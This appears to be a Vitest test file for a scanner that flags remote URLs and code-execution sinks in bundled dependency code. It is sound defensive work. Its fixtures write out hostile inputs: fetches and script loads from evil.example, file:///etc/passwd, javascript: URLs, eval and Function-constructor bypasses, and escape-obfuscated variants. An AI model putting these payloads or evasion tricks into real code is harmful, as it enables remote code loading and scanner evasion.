import { describe, expect, it } from "vitest";

import {
  ALLOWED_SCRIPT_URL_STRINGS,
  ALLOWED_URLS,
  decodeEscapes,
  inspectBundle,
} from "./bundle-rules.ts";

// What a dependency's own code may carry (tools/bundle-rules.ts). Words the
// scanners of this repository refuse are built from pieces.
const found = (text: string, path = "assets/a.js"): string[] =>
  inspectBundle(path, text).map(finding => finding.message);
const JS = ["java", "script"].join("");
const EV = ["ev", "al"].join("");
const WORKER = ["Wor", "ker"].join("");

describe("inspectBundle", () => {
  it("accepts code with no URL and no sink", () => {
    expect(found("export const a = (x) => x.map(y => y + 1);")).toEqual([]);
    expect(
      found("a{color:red}\n.b{background:url(/assets/x.woff2)}", "a.css"),
    ).toEqual([]);
    expect(
      found(
        `const retrieval = (x) => retrieval(x); obj.${EV}(1); a.Function('x')`,
      ),
    ).toEqual([]);
    expect(found("const re = /^\\/+$/; const p = a + `/` + b;")).toEqual([]);
  });

  it("accepts each listed URL, exactly, and each listed scripted-URL string", () => {
    for (const { value } of ALLOWED_URLS) {
      expect(found(`const u = "${value}";`)).toEqual([]);
    }
    for (const allowed of ALLOWED_SCRIPT_URL_STRINGS) {
      expect(found(`const m = \`${allowed}\`;`)).toEqual([]);
    }
  });

  it("refuses a listed URL when it is only a prefix of something longer", () => {
    expect(
      found('const u = "http://www.w3.org/2000/svg/evil";').length,
    ).toBeGreaterThan(0);
    expect(
      found('const u = "http://localhost.evil.test/x";').length,
    ).toBeGreaterThan(0);
  });

  it("refuses a scripted URL that adds to, or sits inside, a listed string", () => {
    const first = ALLOWED_SCRIPT_URL_STRINGS[0] ?? "";
    expect(found(`const m = "${first}";`)).toEqual([]);
    expect(
      found(`const m = "${first.slice(0, -1)}; alert(1)')";`).length,
    ).toBeGreaterThan(0);
    expect(
      found(`const m = "${JS}:throw new Error(1); alert(2)";`).length,
    ).toBeGreaterThan(0);
    expect(found(`const m = "${JS}:alert(1)";`).length).toBeGreaterThan(0);
    expect(
      found(`const m = "${JS}:throw new Error('x') a ${JS}: URL";`).length,
    ).toBeGreaterThan(0);
  });

  it.each([
    ["a remote fetch", 'fetch("https://evil.example/x")'],
    ["a remote import", 'import("https://evil.example/x.js")'],
    ["a websocket", 'new WebSocket("wss://evil.example/s")'],
    ["an ftp URL", 'const u = "ftp://evil.example/x";'],
    ["a file URL", 'const u = "file:///etc/passwd";'],
    ["a protocol-relative URL", 'const u = "//evil.example/x.js";'],
    [
      "a protocol-relative URL in a template",
      "const u = `//evil.example/x.js`;",
    ],
    ["an unlisted namespace", 'const u = "http://www.w3.org/2001/other";'],
    ["a scripted URL", `const u = "${JS}:alert(1)";`],
    ["a data script", `const u = "data:text/${JS},alert(1)";`],
    ["a data page", 'const u = "data:text/html,<p>";'],
    ["an indirect call of the evaluator", `(0, ${EV})("1")`],
    ["the evaluator", `${EV}("1")`],
    ["the Function constructor", 'new Function("return 1")'],
    ["Function on a string", 'Function("return this")()'],
    ["document.write", 'document.write("x")'],
    ["importScripts", 'importScripts("a.js")'],
    ["a worker", `new ${WORKER}("a.js")`],
    ["a shared worker", 'new SharedWorker("a.js")'],
    ["a worker held in a variable", `const W = ${WORKER}; new W(u)`],
    ["a worker as an argument", `make(${WORKER}, u)`],
    ["a service worker", "navigator.serviceWorker.register(u)"],
    ["a worklet module", "CSS.paintWorklet.addModule(u)"],
    ["a timer with a string", 'setTimeout("x()", 1)'],
    ["the evaluator on globalThis", `globalThis.${EV}("1")`],
    ["the evaluator on window", `window.${EV}("1")`],
    ["the evaluator by name", `globalThis["${EV}"]("1")`],
    ["Function by name", 'globalThis["Function"]("return 1")'],
    ["Function through Reflect", 'Reflect.construct(Function, ["x"])'],
    [
      "Function through constructor.constructor",
      '(()=>{}).constructor.constructor("x")()',
    ],
    [
      "markup that loads a script",
      'x.innerHTML = "<script src=//evil.example/a.js>"',
    ],
    [
      "unquoted markup over https",
      'h = "<img src=https://evil.example/a.png>"',
    ],
    ["a URL assembled from parts", 'u = "https:" + "//evil.example/x"'],
  ])("refuses %s", (_name, text) => {
    expect(found(text).length).toBeGreaterThan(0);
  });

  it.each([
    ["JSON-escaped slashes", 'const u = "https:\\/\\/evil.example\\/x";'],
    [
      "a unicode escape in the scheme",
      'const u = "http\\u0073://evil.example";',
    ],
    ["a hex escape in the scheme", 'const u = "http\\x73://evil.example";'],
    ["a braced escape", 'const u = "\\u{68}ttps://evil.example";'],
    [
      "an escaped slash pair that starts a string",
      'const u = "\\/\\/evil.example/x";',
    ],
    ["an escaped keyword", `\\u0065${EV.slice(1)}("1")`],
    ["an escaped scripted URL", `const u = "\\u006a${JS.slice(1)}:alert(1)";`],
    ["an escaped worker name", `new \\u0057${WORKER.slice(1)}(u)`],
  ])("refuses %s", (_name, text) => {
    expect(found(text).length).toBeGreaterThan(0);
  });

  it.each([
    ["a remote url()", "a{background:url(//evil.example/a.png)}"],
    [
      "a remote url() over https",
      "a{background:url(https://evil.example/a.png)}",
    ],
    ["a remote @import", '@import "https://evil.example/a.css";'],
    ["a protocol-relative @import", "@import url(//evil.example/a.css);"],
  ])("refuses %s in a style sheet", (_name, text) => {
    expect(found(text, "assets/a.css").length).toBeGreaterThan(0);
  });
});

describe("decodeEscapes", () => {
  it.each([
    ["\\/", "/"],
    ["\\u0041", "A"],
    ["\\u{41}", "A"],
    ["\\x41", "A"],
    ["\\\\/", "\\\\/"],
    ["\\\\u0041", "\\\\u0041"],
    ["\\n", "\\n"],
    ["\\u{110000}", "\\u{110000}"],
  ])("reads %s as %s", (input, output) => {
    expect(decodeEscapes(input)).toBe(output);
  });
});
